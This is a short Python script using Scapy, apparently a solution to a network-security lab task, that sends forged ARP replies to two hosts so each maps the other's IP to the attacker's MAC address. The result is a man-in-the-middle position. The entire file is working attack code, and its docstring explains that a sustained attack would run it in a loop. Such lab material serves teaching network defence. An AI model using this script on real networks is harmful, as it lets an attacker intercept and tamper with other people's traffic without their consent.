"""
Task 2 -- Two-Way ARP Poisoning (Man-in-the-Middle setup)

Run from Host M. Poisons BOTH victims simultaneously:
  - Tells Host A that Host B's IP -> Host M's MAC
  - Tells Host B that Host A's IP -> Host M's MAC

Once both directions are poisoned, all traffic between A and B routes
through M -- the foundation for a full Man-in-the-Middle position.

Note: ARP entries can expire and be refreshed by the OS, so a single
poisoning pass may get overwritten within seconds/minutes. For a
sustained attack this would typically run in a loop.
"""

from scapy.all import *

M_MAC = "02:42:0a:09:00:69"
A_IP, A_MAC = "10.9.0.5", "02:42:0a:09:00:05"
B_IP, B_MAC = "10.9.0.6", "02:42:0a:09:00:06"

# Tell A that B's IP -> M's MAC
poison_A = ARP(op=2, psrc=B_IP, hwsrc=M_MAC, pdst=A_IP, hwdst=A_MAC)
ether_A = Ether(dst=A_MAC)

# Tell B that A's IP -> M's MAC
poison_B = ARP(op=2, psrc=A_IP, hwsrc=M_MAC, pdst=B_IP, hwdst=B_MAC)
ether_B = Ether(dst=B_MAC)

print("Poisoning both A and B...")
sendp(ether_A / poison_A)
sendp(ether_B / poison_B)
print("Both sides poisoned.")
